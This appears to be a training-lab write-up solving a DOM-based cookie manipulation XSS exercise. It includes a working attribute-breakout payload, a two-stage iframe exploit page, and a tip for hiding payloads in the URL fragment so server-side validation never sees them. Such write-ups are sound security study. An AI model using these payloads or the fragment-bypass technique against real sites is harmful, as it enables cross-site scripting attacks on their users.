# Lab 5 — DOM-based: DOM-based cookie manipulation

**Level:** Practitioner | **Status:** Solved

## The setup

Goal: inject a cookie that causes XSS on a *different* page, call `print()`. The lab description explicitly flags that the exploit server is needed to walk the victim through two separate page loads.

**Source** — every product page runs:

```js
document.cookie = 'lastViewedProduct=' + window.location + '; SameSite=None; Secure'
```

The cookie is set to the full current URL, completely unescaped.

**Sink** — a "Last viewed product" link, present in the nav on every page, is rendered **server-side** from that same cookie's raw value, dropped straight into a single-quoted `href` attribute with no escaping:

```html
<a href='<cookie value>'>Last viewed product</a>
```

## Why two page loads are required

Cookie poisoning happens on page load A (client-side JS above). The poisoned value only gets reflected into HTML on a **later, separate** page load B that reads the cookie back out server-side. A single visit can't do both.

## Payload

```
1'><img src=1 onerror=print()>
```

The `'>` breaks out of the `href` attribute entirely, turning the rest into a real, parsed `<img>` element that fires `onerror=print()` immediately on render — no click needed.

## Debugging detour: server-side validation blocked the obvious injection point

Putting the payload directly in `productId` got rejected server-side with a JSON `"Invalid product ID"` error — the page (and its cookie-setting script) never even rendered.

**Fix: use the URL fragment instead.** Fragments (`#...`) are never sent to the server at all — pure client-side. So:

```
/product?productId=1#'><img src=1 onerror=print()>
```

The server only ever sees the valid `productId=1` and renders normally, but `window.location` (read entirely client-side by the cookie script) still includes the fragment — so the cookie gets poisoned anyway.

## Exploit server body

Two-stage iframe: load the fragment-payload URL first (`onload` poisons the cookie), then redirect the same iframe to the homepage (reads the poisoned cookie back out, breaks out of the `href`, `print()` fires automatically):

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1#%27%3E%3Cimg%20src%3D1%20onerror%3Dprint()%3E" onload="step2()"></iframe>

<script>
    var triggered = false;
    function step2() {
        if (triggered) return;
        triggered = true;
        document.querySelector('iframe').src = "https://YOUR-LAB-ID.web-security-academy.net/";
    }
</script>
```

## General lesson (broadly useful)

When a client-side sink reads `window.location`/`location.href` in full, and the obvious query-parameter injection point is validated server-side, try moving the payload into the URL **fragment**. It reaches client-side JS identically but is invisible to any server-side check, since fragments are a browser-only concept never included in the actual HTTP request.

---

[← Lab 4](./lab-04.md) · [All DOM-based labs](./README.md)
